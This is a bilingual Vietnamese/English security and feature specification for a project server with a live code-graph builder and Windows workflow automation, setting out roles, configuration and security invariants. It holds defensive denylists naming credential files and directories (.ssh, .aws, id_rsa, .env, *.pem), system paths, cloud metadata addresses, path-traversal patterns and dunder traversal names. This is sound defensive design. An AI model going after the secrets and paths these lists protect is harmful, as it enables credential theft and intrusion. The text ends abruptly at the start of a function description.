# Feature & Security Specification: Dedicated Per-Project Server, Live Graph Builder & Dynamic Windows-First Workflow Automation

- **Feature ID**: `ges-live-graph-and-workflows`
- **Status**: Authoritative Draft (Phase 1 Ready for Planning & Implementation)
- **Target Branch**: `develop-ges` (verified active branch)
- **Target Pilot Endpoint**: `http://192.168.80.70:8090` (Ubuntu Server + PostgreSQL 16 + Nginx LAN Proxy)
- **Source Architecture Baseline**: [dynamic_client_workflow_spec.md](file:///home/andrew/.gemini/antigravity/brain/be85ca54-5b2f-4748-9dd9-13dba08be9f0/dynamic_client_workflow_spec.md) (`v2.2 — Finalized`)
- **Language**: Bilingual Vietnamese prose with exact English identifiers, schemas, SQL DDL, API routes, and security contracts.

---

## 1. Background, Dedicated Server Scope & Target Personas

### 1.1 Bối cảnh & Mục tiêu
Project-Brain tại GES ODC cần giải quyết hai bài toán liên thông nhưng tách bạch lộ trình triển khai:

1. **Trụ cột A — Giai đoạn 1 (Ưu tiên cao nhất / Priority 1): UI Server Source Picker + Live Build SSE + Progressive Graph Viewer**
   - Cho phép `admin`, `pm`, `tech_lead` duyệt an toàn các thư mục mã nguồn nằm trên Server dự án qua Web UI (`/app/graph/explorer`), chạy Dry-Run Pre-Flight để xem trước số file Code (AST) và Docs (tự động tách sang Document Hub), kích hoạt/hủy tiến trình Build Graph bất đồng bộ, và **xem trực tiếp đồ thị `#codegraphNetwork` (`vis.Network`) tăng trưởng theo thời gian thực qua SSE** trước khi nạp Full Graph Explorer.
2. **Trụ cột B — Giai đoạn 2–4: Nền tảng Workflow Tự động hóa Động Ủy quyền cho Client Windows-First**
   - Cho phép các máy trạm **Windows 10/11** trong LAN ODC chạy `pb_runner` (kết nối **outbound-only** về Server, không mở cổng inbound) đăng ký động năng lực (`capabilities` khai báo bằng JSON Schema), thực thi tự động hóa Web AE / nội bộ qua Chrome Profile riêng biệt dưới sự bảo vệ của **Scoped Task Lease** ký HMAC-SHA256 dùng một lần, kết hợp **Visual Drag-and-Drop Workflow Studio** (`/app/workflows`, 100% air-gap offline) và tích hợp sẵn node **`server.graphify.build_source`** từ Trụ cột A.

### 1.2 Mô hình Dedicated Per-Project Server (`PB_SERVER_MODE=dedicated_project`)
Quyết định kiến trúc đã khóa:

- **1 Project-Brain Server Instance = 1 Đại dự án / ODC chuyên biệt** (ví dụ: `PB_ENGAGEMENT_NAME="Hospital Suite ODC"`). Không gộp nhiều BU/khách hàng khác nhau vào chung một instance.
- **Tái sử dụng `project_id` + phân cấp IAM (`Admin -> PM -> Team`)** hiện có của hệ thống như các **Phân hệ / Workstream độc lập (Sub-Projects)** bên trong đại dự án (ví dụ: `core-emr`, `zalo-miniapp`, `agent-hub`). Mỗi Phân hệ có PM, danh sách thành viên (`allowed_projects`), các `source_id` CodeGraph, lịch sử build và bộ Workflow riêng biệt.
- **Cô lập DB hiện hành**: Giữ nguyên cơ chế Multi-DB / Multi-Schema (`OM_MULTI_DB_ENABLED=true`, `PB_PROJECT_DB_PREFIX=pb_ges_proj_`) cấu hình tại [deploy/ges/.env.ges.example](file:///home/andrew/Documents/local-device/Project-Brain/deploy/ges/.env.ges.example#L19-L28).
- **Cấu hình Workspace 100% qua biến môi trường (Fail-Closed)**: Không hardcode đường dẫn repo. Bổ sung vào [config.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/core/config.py) và [deploy/ges/.env.ges.example](file:///home/andrew/Documents/local-device/Project-Brain/deploy/ges/.env.ges.example):

| Biến môi trường | Mặc định | Ý nghĩa & Hành vi |
|---|---|---|
| `PB_SERVER_MODE` | `standard` | Đặt `dedicated_project` để bật chế độ Dedicated Per-Project Server, bắt buộc fail-closed auth & workspace root. |
| `PB_ENGAGEMENT_NAME` | `""` | Tên đại dự án hiển thị trên UI/header & audit log (vd: `"Hospital Suite ODC"`). |
| `PB_PROJECT_WORKSPACE_ROOT` | `""` | **Bắt buộc** ở chế độ `dedicated_project` cho mọi thao tác Browse/Preview/Build. Nếu rỗng, không tồn tại hoặc không phải thư mục hợp lệ → **Fail-Closed (`503 workspace_root_unconfigured`)**. |
| `PB_EXTRA_WORKSPACE_ROOTS` | `""` | Tùy chọn, danh sách đường dẫn tuyệt đối phân tách dấu `,` (hoặc `;` trên Windows). Mỗi root đều phải qua chuẩn hóa `realpath`, cấm trùng lặp hoặc trỏ vào system/credential prefix (`/etc`, `/proc`, `/sys`, `/root`, `/dev`, `/boot`, `.ssh`, `.aws`, `.gnupg`). |
| `PB_MAX_CONCURRENT_GRAPH_BUILDS` | `2` | Giới hạn toàn cục số job build graph chạy đồng thời (clamp `1..8`). |
| `PB_GRAPH_PREVIEW_MAX_NODES` | `300` | Số node tối đa trong mỗi snapshot SSE `graph_preview` (cho phép `50..350`, khuyến nghị `250..350`). |
| `PB_GRAPH_PREVIEW_MAX_EDGES` | `500` | Số cạnh tối đa trong mỗi snapshot SSE `graph_preview` (nhỏ hơn `MAX_VIS_EDGES = 600` tại [app.js](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/app.js#L6526)). |
| `PB_WF_LEASE_SIGNING_KEY` | fallback `PB_SECRET_KEY` | Khóa ký HMAC-SHA256 cho Scoped Task Lease (GĐ 2+); bắt buộc đặt giá trị ngẫu nhiên >= 32 bytes khi `PB_SERVER_MODE=dedicated_project`. |
| `PB_WF_LEASE_MAX_TTL_SECONDS` | `300` | TTL tối đa cho một task lease (clamp `10..1800`). |
| `PB_WF_KILL_SWITCH_TIMEOUT_MS` | `2000` | SLA hủy/thu hồi Client & Lease tối đa `< 2s`. |
| `PB_WF_ALLOWED_CLIENT_CIDRS` | `192.168.80.0/24,127.0.0.1/32` | Allowlist CIDR nội bộ LAN cho đăng ký & kết nối outbound của Windows `pb_runner`. |
| `PB_WF_MAX_SCREENSHOT_BYTES` | `5242880` (5 MiB) | Giới hạn kích thước mỗi ảnh chụp bằng chứng từ client runner. |
| `PB_WF_ARTIFACTS_ROOT` | `./data/workflow_artifacts` | Thư mục lưu artifact/screenshot được jail theo `project_id` thông qua `resolve_project_jailed_path`. |

### 1.3 Grounded Codebase Baseline & Khoảng trống Hiện tại (Bắt buộc xử lý)
Qua kiểm tra trực tiếp mã nguồn trên nhánh `develop-ges`, các phát hiện sau ảnh hưởng trực tiếp tới thiết kế:

1. **Discrepancy về Capability & Role (10 ODC Roles + legacy `client`)**:
   - [default_roles_seed.json](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/default_roles_seed.json) định nghĩa **10 vai trò ODC**: `admin`, `pm`, `tech_lead`, `ba`, `developer`, `dev_fe`, `dev_be`, `qc`, `trainee`, `auditor` (+ tài khoản kế thừa `client` có `portal:only` tại [auth.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/routes/auth.py#L94-L101)).
   - Trong khi đó, [auth.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/routes/auth.py#L44-L103) `PERSONA_CAPABILITIES` chỉ liệt kê 9 khóa (thiếu `dev_fe`, `dev_be`), còn [presets.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/presets.py#L54-L248) có 8 preset. Tên chuẩn của vai trò chi tiết nằm ở `role_preset` (được `_resolve_token` tại [auth.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/routes/auth.py#L960-L995) trả về và [role_catalog.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/role_catalog.py#L1295-L1302) giải quyết).
   - **QUAN TRỌNG**: `default_roles_seed.json` hiện cấp `code:sync` và `kb:build` cho **`developer`, `dev_fe`, `dev_be`** nhưng **KHÔNG cấp `code:sync` cho `pm`**! Nếu GĐ 1 kiểm tra `capability="code:sync"` sẽ **SAI** (cho phép dev và chặn PM). Do đó spec bắt buộc thêm capability riêng **`graph:build`** (và các capability `workflow:*` cho GĐ 2–3) vào [role_catalog.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/role_catalog.py) + `default_roles_seed.json`, đồng thời khóa chéo theo `role_preset` canonical (Fail-Closed).
2. **Path Validation & Symlink Gap trong Graphify**:
   - [graphify.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/routes/graphify.py#L100-L109) `_validate_local_path()` đang kiểm tra theo `Path.cwd().resolve()`, không phải `PB_PROJECT_WORKSPACE_ROOT`.
   - [extractor.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/extractor.py#L3317-L3326) khi nhận `scoped_paths` gọi `(ws_root / p).resolve()` mà **không kiểm tra `relative_to(ws_root)` hay `is_symlink()`** (khác với `discover_workspace_docs` ở [extractor.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/extractor.py#L236-L240)).
   - [extractor.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/extractor.py#L175-L194) `IGNORED_DIRS` hiện **thiếu `bin` và `obj`** (mặc dù `DOC_DISCOVERY_IGNORED_DIRS` ở dòng 196–208 đã có).
   - [hub_bootstrap.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/hub_bootstrap.py#L115-L120) chỉ kiểm tra `PB_WORKSPACE_ROOT` nếu biến được đặt (fail-open).
3. **External CDN đang tồn tại trong SPA**:
   - [index.html](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/index.html#L12-L16) và [index.html](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/index.html#L272) đang nạp Google Fonts, FontAwesome CDN (`cdnjs.cloudflare.com`) và **`vis-network.min.js` từ `https://unpkg.com/...`**.
   - [api.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/api.py#L225-L233) `_DEFAULT_CSP_HEADER` đang mở `https://unpkg.com`, `https://fonts.googleapis.com`, `https://fonts.gstatic.com`, `https://cdnjs.cloudflare.com`.
   - `static/vendor/` hiện chỉ có `dompurify.min.js`. Phải vendor `vis-network.min.js` nội bộ cho GĐ 1 (khuyến nghị) và **bắt buộc 100% Zero-CDN** cho `/app/workflows` ở GĐ 3.
4. **Auth Middleware & Read-Only POSTs**:
   - Các route đọc hiện có trong [graphify.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/routes/graphify.py#L663-L957) chỉ dựa vào `rest_auth_middleware` (chỉ `promote_branch` gọi `_require_capability` trực tiếp). Mọi route mới GĐ 1 và GĐ 2–4 **bắt buộc** gọi `_require_capability(..., require_auth=True)` trực tiếp bên trong handler.
   - [api.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/api.py#L118-L131) `_READ_ONLY_POST_ROUTES` **KHÔNG ĐƯỢC** thêm `/graphify/workspace-preview` để ngăn tài khoản `reader` (hoặc `trainee`/`auditor`) gọi dry-run scan.
5. **Nginx Reverse Proxy**:
   - [deploy/ges/nginx-ges.conf](file:///home/andrew/Documents/local-device/Project-Brain/deploy/ges/nginx-ges.conf) đã có `ges_no_query` (không ghi query string vào log — rất tốt) và strip các header giả mạo (`X-User-Id`, `X-PB-Role`, ...). Cần bổ sung location blocks riêng cho `/graphify/` (SSE `proxy_read_timeout 3600s`, `proxy_buffering off`), `/workflows/runs/` (SSE) và `/ws/clients/connect` (WebSocket `Upgrade` + `Connection "upgrade"`), **lặp lại đầy đủ** bộ `proxy_set_header` strip header giả mạo vì Nginx ghi đè toàn bộ kế thừa trong `location`.
6. **SSE Auth Pattern hiện có của Repo**:
   - [pm_copilot.js](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/modules/pm_copilot.js#L1735-L1751) sử dụng `PBWorkbench.apiFetch` + `Accept: text/event-stream` + `PBWorkbench.getAuthHeaders()` + `ReadableStream` parser (KHÔNG dùng `EventSource` kèm `?token=...` để tránh lộ token). GĐ 1 và GĐ 3 bắt buộc tuân theo cùng pattern này + hỗ trợ header `Last-Event-ID`.
   - [api.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/api.py#L1115-L1122) `add_sse_headers` đã tự động thêm `X-Accel-Buffering: no` và `Cache-Control: no-cache` cho `text/event-stream`.
7. **Dependencies trong [pyproject.toml](file:///home/andrew/Documents/local-device/Project-Brain/pyproject.toml)**:
   - Hiện có `fastapi`, `uvicorn`, `httpx`. Chưa khai báo `jsonschema`, `websockets` (hoặc `uvicorn[standard]`), hay `playwright`. Spec xác định rõ:
     - GĐ 2 Server: bổ sung `jsonschema>=4.21` (validate Capability JSON Schema & step inputs) và kiểm tra WebSocket backend (`websockets` / `uvicorn[standard]`).
     - GĐ 2 Windows `pb_runner`: đóng gói `playwright` tách riêng trên máy client Windows (KHÔNG cài `playwright` trên Ubuntu Server).
8. **CodeGraph & Migrations**:
   - Migration mới nhất là [017_m8_v2_self_learning.sql](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/migrations/017_m8_v2_self_learning.sql) → migration mới lần lượt là **`018_graph_build_jobs.sql`** và **`019_dynamic_workflows.sql`**.
   - [core/db.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/core/db.py#L31-L92) `_MASTER_ONLY_TABLES` quản lý bảng Master DB; `run_migrations()` tại [core/db.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/core/db.py#L431-L520) tự chạy mọi file `.sql` theo thứ tự tên file trên Master DB.
   - M8 v2 tự học lỗi đã có [mistake_consolidator.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/mistake_consolidator.py#L807) `ingest_mistake_report(...)` với `ALLOWED_REPORT_KINDS = ("pb_test", "pb_review", "pb_security", "mcp_agent", "contradiction")` và `VALID_SIGNAL_SOURCES` ở dòng 85–95.
9. **Frontend Tab & Routing**:
   - Tab Graph Explorer hiện là `#codeGraphTab` tại route `/app/graph/explorer` ([index.html](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/index.html#L1281-L1391), [app.js](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/app.js#L762)), dùng `#codegraphNetwork` và hàm `renderCodeGraph(nodes, edges)` ([app.js](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/app.js#L6417)).
   - Thanh điều hướng sidebar theo vai trò nằm ở [persona_nav.js](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/modules/persona_nav.js#L101-L195) (`ROLE_CORE_NAV`, `SECONDARY_NAV_ORDER`, `canShowNavLink`).

### 1.4 Target Personas & Tóm tắt Nhu cầu

| Vai trò (`role_preset`) | `base_role` | GĐ 1: Browse/Preview/Build/Cancel Graph | GĐ 1: Xem Graph & Trạng thái Build | GĐ 2–3: Thiết kế/Sửa/Chạy Workflow (trong Sub-Project) | GĐ 2–4: Approve/Revoke Client & High-Risk Gate | GĐ 4: MCP Tools mới |
|---|---|---|---|---|---|---|
| `admin` | `admin` | ✅ Toàn bộ Sub-Project | ✅ Toàn bộ | ✅ Toàn bộ Sub-Project | ✅ Toàn bộ | ✅ Cả 2 (`trigger`, `get_run`) |
| `pm` | `collaborator` | ✅ Chỉ Sub-Project được gán | ✅ Chỉ Sub-Project được gán | ✅ Chỉ Sub-Project được gán | ✅ Chỉ Sub-Project được gán | ✅ Cả 2 |
| `tech_lead` | `collaborator` | ✅ Chỉ Sub-Project được gán | ✅ Chỉ Sub-Project được gán | ✅ Chỉ Sub-Project được gán | ❌ `403` | ✅ Cả 2 |
| `ba` | `collaborator` | ❌ `403` | ✅ Read-only (Sub-Project) | ✅ Chỉ Sub-Project được gán | ❌ `403` | ✅ Cả 2 (theo policy Sub-Project) |
| `qc` | `collaborator` | ❌ `403` | ✅ Read-only (Sub-Project) | ✅ Chỉ Sub-Project được gán | ❌ `403` | ✅ Cả 2 |
| `developer` | `collaborator` | ❌ `403` | ✅ Read-only (Sub-Project) | ❌ `403` (Xem run nếu cần: read-only) | ❌ `403` | ⚠️ Chỉ `get_workflow_run` (read) |
| `dev_fe` | `collaborator` | ❌ `403` | ✅ Read-only (Sub-Project) | ❌ `403` | ❌ `403` | ⚠️ Chỉ `get_workflow_run` (read) |
| `dev_be` | `collaborator` | ❌ `403` | ✅ Read-only (Sub-Project) | ❌ `403` | ❌ `403` | ⚠️ Chỉ `get_workflow_run` (read) |
| `trainee` | `reader` | ❌ `403` | ✅ Read-only (Sub-Project) | ❌ `403` | ❌ `403` | ❌ Không cấp |
| `auditor` | `reader` | ❌ `403` | ✅ Read-only status/audit (không browse FS) | ❌ `403` (Chỉ đọc `workflow_audit_logs`) | ❌ `403` | ❌ `__none__` (hard-deny) |
| `client` (`portal:only`) | `reader` | ❌ `403` | ❌ `403` | ❌ `403` | ❌ `403` | ❌ Không cấp |

> **Ghi chú Anti-Spoofing**: `admin` preview persona trên UI (`localStorage` `pb_admin_preview_persona` trong [persona_nav.js](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/modules/persona_nav.js#L19)) chỉ là lớp hiển thị UX; Backend luôn xác thực từ token/session thật trên DB.

---

## 2. Formal Verification & Security Invariants (`INV-WF-01` .. `INV-WF-12`)

Mọi implementation ở GĐ 1–4 **PHẢI** thỏa mãn đồng thời 12 bất biến sau. Vi phạm bất kỳ bất biến nào là blocker bảo mật cấp Critical.

| ID | Bất biến | Quy tắc cưỡng chế (Enforcement Contract) | Giai đoạn |
|---|---|---|---|
| **INV-WF-01** | **Fail-Closed Workspace Root** | Khi `PB_PROJECT_WORKSPACE_ROOT` rỗng, không tồn tại, là symlink trỏ ra ngoài/system dir, hoặc không phải directory → mọi endpoint `/graphify/workspace-*` và `/graphify/build-jobs` (POST) trả **`503 Service Unavailable`** với mã `workspace_root_unconfigured`. Tuyệt đối **không fallback** về `Path.cwd()`, `/`, `/home`, hay `$HOME`. | GĐ 1+ |
| **INV-WF-02** | **Path Traversal & Canonicalization** | Mọi `path` / `dir_path` từ client phải bị từ chối (`400`) nếu: chứa `\x00`, CRLF/control chars, `..` path segment, backslash traversal `..\\`, Windows drive prefix (`C:\`) trên Linux, hoặc sau khi `os.path.realpath()` / `Path.resolve()` **không thỏa `resolved.is_relative_to(allowed_root)`** (kiểm tra bằng `is_relative_to`, tuyệt đối không dùng `str.startswith()` vì lỗi prefix `/data/proj` vs `/data/proj-secret`). | GĐ 1+ |
| **INV-WF-03** | **Symlink / Reparse-Point Escape** | Trên Server (`workspace_guard.py`): mọi thành phần đường dẫn từ `allowed_root` tới thư mục đích, mọi entry thư mục con khi browse, và mọi file khi preview/build đều kiểm tra `os.path.islink()` (và trên Windows kiểm tra reparse point); **mọi symlink trỏ ra ngoài `allowed_root` hoặc symlink ở cấp file bị bỏ qua & gắn cờ cảnh báo** (từ chối `400 symlink_escape_blocked` nếu người dùng chọn trực tiếp). `os.walk(..., followlinks=False)` bắt buộc. Không truyền đường dẫn chưa kiểm chứng vào `GraphifyExtractor.extract_workspace(scoped_paths=...)`. | GĐ 1+ |
| **INV-WF-04** | **Sensitive File Exclusion & Secret Masking** | Danh sách denylist cứng (không thể ghi đè qua request payload): dirs `{.git, .projectbrain, .agents, .gemini, node_modules, .venv, venv, env, __pycache__, .pytest_cache, .ruff_cache, .mypy_cache, dist, build, bin, obj, target, coverage, .next, .nuxt, .turbo, .cache, .idea, .vscode, .ssh, .aws, .gnupg, graphify-out, vendor}`; files `{.env, .env.*, *.key, *.pem, *.pfx, *.p12, *.crt.key, *.jks, *.keystore, id_rsa*, id_ed25519*, id_ecdsa*, .npmrc, .pypirc, .netrc, credentials.json, secrets.yaml, secrets.yml, secrets.json, *.tfvars, tfstate, *.tfstate}`. Mọi chuỗi log SSE, error detail, `node_label`/snippet gửi UI phải qua `mask_text()` của [dlp.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/dlp.py#L733). | GĐ 1+ |
| **INV-WF-05** | **Strict RBAC Matrix** | Kiểm tra kép tại Backend qua `_require_capability(..., require_auth=True)` + bảng capability mới trong `role_catalog.py` & `default_roles_seed.json` + kiểm tra allowlist `role_preset` canonical: GĐ 1 mutating (`workspace-roots`, `workspace-browse`, `workspace-preview`, `build-jobs` POST, `cancel`) CHỈ cho **`admin`, `pm`, `tech_lead`**; GĐ 2–3 design/run (`workflow:design`, `workflow:run`) CHỈ cho **`admin`, `pm`, `tech_lead`, `ba`, `qc`**; Approve/Revoke Client & High-Risk Gate (`workflow:manage_clients`, `workflow:approve_high_risk`) CHỈ cho **`admin`, `pm`**. Từ chối với **`403 Forbidden`** và ghi audit denial (`_record_capability_denial`). `auditor` hard-deny LLM/MCP/build/design; `client` (`portal:only`) bị `403` toàn bộ `/graphify/*`, `/workflows/*`, `/ws/clients/*`. | GĐ 1–4 |
| **INV-WF-06** | **Sub-Project (`project_id`) Isolation** | Mọi tài nguyên (build job, workflow definition, version, run, step run, client binding, task lease, approval, artifact, audit log) gắn cứng với `project_id` không rỗng (`^[a-z0-9][a-z0-9._-]{0,63}$`). Tài khoản không có `allowed_projects="*"` bị kiểm tra `is_project_allowed(project_id, allowed_projects)` trên MỌI query đọc, ghi, SSE stream, artifact download, và client approval. Client chỉ được nhận task từ các `project_id` nằm trong `workflow_clients.allowed_projects_json` (và giao với quyền người trigger). Truy cập chéo trả **`403`** (hoặc `404` tránh enumeration ID ở route detail). | GĐ 1–4 |
| **INV-WF-07** | **Single-Use HMAC-SHA256 Scoped Task Lease** | Mỗi step ủy quyền cho Client tạo 1 bản ghi `workflow_task_leases` độc lập kèm token cấu trúc `pblease.v1.<base64url(payload)>.<base64url(hmac_sha256)>`. Payload khóa chặt: `jti` (UUIDv4), `nonce` (16 bytes CSPRNG), `lease_version`, `run_id`, `step_run_id`, `client_id`, `project_id`, `capability_id`, `allowed_url_prefixes`, `max_duration_sec`, `risk_level`, `iat`, `exp` (`exp - iat <= PB_WF_LEASE_MAX_TTL_SECONDS`). Verification phía Server dùng `hmac.compare_digest()`. **Atomic single-use**: `UPDATE workflow_task_leases SET status='consumed', consumed_at=? WHERE jti=? AND status='issued' AND exp > ?` phải có `rowcount == 1`; replay, hết hạn, sai chữ ký, sai `client_id`/`capability_id`/`project_id` đều bị từ chối (`403 lease_invalid`) + ghi audit cảnh báo bảo mật. | GĐ 2–4 |
| **INV-WF-08** | **URL Prefix Allowlist & Anti-SSRF on Client** | Trong lease `allowed_url_prefixes` chỉ chứa origin + prefix hợp lệ (vd: `https://ae.internal.local/app/`), **không** chứa `*` wildcard domain, **không** chứa userinfo (`user:pass@`), **không** chứa IMDS (`169.254.169.254`, `metadata.google.internal`, `fd00:ec2::254`). Windows `pb_runner` thực thi **pre-navigation + Playwright `page.route()` interceptor** chặn mọi top-level navigation / popup / redirect / XHR ra ngoài prefix được cấp phép (trừ static asset same-origin). Scheme bắt buộc `http`/`https` (chặn `file://`, `javascript:`, `chrome://`, `data:` cho top-level navigation). | GĐ 2–4 |
| **INV-WF-09** | **Kill Switch `< 2s` Revocation** | Khi `admin`/`pm` bấm Revoke/Disable Client hoặc Kill Run/Task: Server đồng thời (1) cập nhật DB `workflow_clients.status='revoked'` hoặc `workflow_task_leases.status='revoked'`, (2) phát tín hiệu ưu tiên `control.kill` trực tiếp qua kết nối WebSocket đang mở (nếu Long-Poll thì trả tức thời trong vòng lặp poll `< 500ms`), (3) đóng socket WS của client nếu revoke toàn cục, (4) từ chối mọi callback `/ack`, `/log`, `/artifact`, `/complete` tiếp theo của lease đã hủy. Mục tiêu end-to-end từ lúc API trả `200` đến lúc runner abort trình duyệt/process: **`<= 2000ms`**. | GĐ 2–4 |
| **INV-WF-10** | **Safe Non-`eval` Expression Resolver** | Biểu thức động `{{trigger.input.foo}}`, `{{steps.s1.output.items[0].id}}`, `{{env_meta.project_id}}` được parse bằng **recursive-descent/whitelist AST parser nhỏ gọn viết tay** — **TUYỆT ĐỐI CẤM** `eval()`, `exec()`, `new Function()`, Jinja2 template execution, `getattr()` tự do, hay dunder traversal (`__class__`, `__globals__`, `__proto__`, `constructor`, `prototype`). Giới hạn cứng: độ sâu lồng nhau `<= 8`, độ dài biểu thức `<= 512` chars, số node/toán tử `<= 64`, không vòng lặp/regex ReDoS. Hỗ trợ toán tử so sánh thuần dữ liệu cho nhánh `if/switch`: `==`, `!=`, `<`, `<=`, `>`, `>=`, `in`, `contains`, `exists`, `and`, `or`, `not`. | GĐ 2–4 |
| **INV-WF-11** | **Bidirectional DLP, Prompt-Injection Sanitization & Immutable Audit** | **Outbound (Server -> Client)** và **Inbound (Client -> Server)** mọi JSON payload, log, extracted DOM text đi qua [dlp.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/dlp.py): chặn cứng (`400 secret_blocked`) khi khớp `BLOCKING_SECRET_RULES` (`pem-private-key`, `aws-access-key`, `github-token`, `gitlab-token`, `slack-token`, `stripe-live-key`, `provider-sk-key`, `codevista-token`, `projectbrain-token`, `google-api-key`) nếu `PB_GATEWAY_BLOCK_SECRETS=true`, và `mask_object()`/`mask_text()` trước khi lưu DB hoặc stream SSE. **Anti Prompt Injection**: mọi text thu thập từ Web AE trước khi đưa vào AI/KB/RAG/Copilot phải bọc nonce boundary và lọc bằng `strip_prompt_injection_delimiters()`, `strip_memory_echo_blocks()`, `strip_external_markdown_images()` từ [security_guards.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/security_guards.py#L745-L880). **Immutable Audit Log**: bảng `workflow_audit_logs` chỉ cho phép `INSERT` (không tạo endpoint `UPDATE`/`DELETE`; lưu metadata + hash SHA-256 của payload thay vì plaintext secret). | GĐ 1–4 |
| **INV-WF-12** | **100% Air-Gap Offline UI & Strict CSP** | Giao diện `/app/workflows` (GĐ 3) và bản harden của `/app/graph/explorer` (GĐ 1) **KHÔNG** tải bất kỳ script, CSS, font, hay hình ảnh nào từ CDN internet (`unpkg.com`, `cdnjs.cloudflare.com`, `fonts.googleapis.com`, `fonts.gstatic.com`, ...). Mọi thư viện bên thứ ba (`vis-network.min.js`, `dompurify.min.js`, icons/SVG nội bộ) phải vendor trong `src/projectbrain/server/static/vendor/`. Mọi dữ liệu động từ repo/log/client DOM được render qua `textContent` hoặc `DOMPurify.sanitize()`. CSP ở chế độ `dedicated_project` khóa chặt: `default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; font-src 'self' data:; img-src 'self' data: blob:; connect-src 'self' ws: wss:; object-src 'none'; frame-ancestors 'none';` (loại bỏ `'unsafe-inline'` cho `script-src` khi dọn xong inline `<script>` ở [index.html](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/index.html#L7-L9)). | GĐ 1 (vendor `vis-network`) & GĐ 3 (100% Zero-CDN) |

---

## 3. Detailed Functional Specification by Phase

### 3.1 Phase 1 (Priority 1): UI Server Source Picker + Live Build SSE + Progressive Graph Viewer

#### 3.1.1 Bổ sung Quyền hạn (RBAC Catalog Update)
Cập nhật [role_catalog.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/role_catalog.py) và [default_roles_seed.json](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/default_roles_seed.json):

- Thêm vào nhóm `code_mcp` của `PERMISSION_CATALOG`:
  ```python
  {
      "id": "graph:build",
      "group": "code_mcp",
      "label": "Browse Server & Build Graph / Duyệt thư mục Server & Build Graph",
      "description": "Browse server workspace roots, run dry-run previews, start/cancel async CodeGraph build jobs.",
      "admin_only": False,
  }
  ```
- Seed `graph:build` **CHỈ** cho: `admin`, `pm`, `tech_lead`. (Không seed cho `ba`, `qc`, `developer`, `dev_fe`, `dev_be`, `trainee`, `auditor`, `client`).
- **Defense-in-Depth**: Helper `_require_graph_builder(request, project_id)` trong `graphify.py` gọi `_require_capability(request, min_role="collaborator", capability="graph:build", project_id=project_id, require_auth=True)` **VÀ** xác minh `role_preset` (hoặc `role == "admin"`) nằm trong `{"admin", "pm", "tech_lead"}` (ngăn chặn việc custom override hoặc nâng cấp DB cũ vô tình cấp quyền browse server cho dev).
- Helper `_require_graph_viewer(request, project_id)` gọi `_require_capability(request, min_role="reader", project_id=project_id, require_auth=True)` (tự động chặn `client` `portal:only` và chặn truy cập ngoài `allowed_projects`). Riêng `auditor` chỉ được đọc trạng thái build jobs (không xem raw code snippet).

#### 3.1.2 `workspace_guard.py` (Module mới: `src/projectbrain/graphify_engine/workspace_guard.py`)
Trách nhiệm duy nhất: biên giới bảo mật filesystem & phát hiện metadata repo.

1. **`get_allowed_workspace_roots() -> List[WorkspaceRoot]`**:
   - Đọc `env.project_workspace_root` và `env.extra_workspace_roots` (hoặc đọc tươi từ `os.getenv` để hỗ trợ test/env reload an toàn).
   - Nếu `PB_PROJECT_WORKSPACE_ROOT` rỗng hoặc không tồn tại / không phải directory → raise `WorkspaceRootUnconfiguredError` → HTTP `503`.
   - Áp dụng danh sách cấm `_FORBIDDEN_SYSTEM_PREFIXES` và `_FORBIDDEN_CREDENTIAL_DIRS` (kế thừa từ [hub_bootstrap.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/hub_bootstrap.py#L63-L75)).
   - Gán `root_id` xác định (vd `"primary"` cho root chính, `"extra_1"`, `"extra_2"` hoặc alias an toàn `root_<sha256[:8]>`) để UI chọn root mà **không cần tin tuyệt đối chuỗi đường dẫn gốc từ client**.
2. **`resolve_safe_dir(root_id: str, rel_path: str) -> Path`**:
   - Reject `\x00`, CRLF, absolute path (`/`, `\`, `C:\`), segment `..`, symlink ở bất kỳ đoạn path nào từ `root_path` đến đích.
   - `candidate.resolve(strict=True).is_relative_to(root_path.resolve(strict=True))`.
   - Trả `Path` đã chuẩn hóa; mọi lỗi → HTTP `400` (`invalid_path` / `symlink_escape_blocked` / `path_outside_root`).
3. **`browse_directory(root_id, rel_path, project_id, branch, max_entries=500)`**:
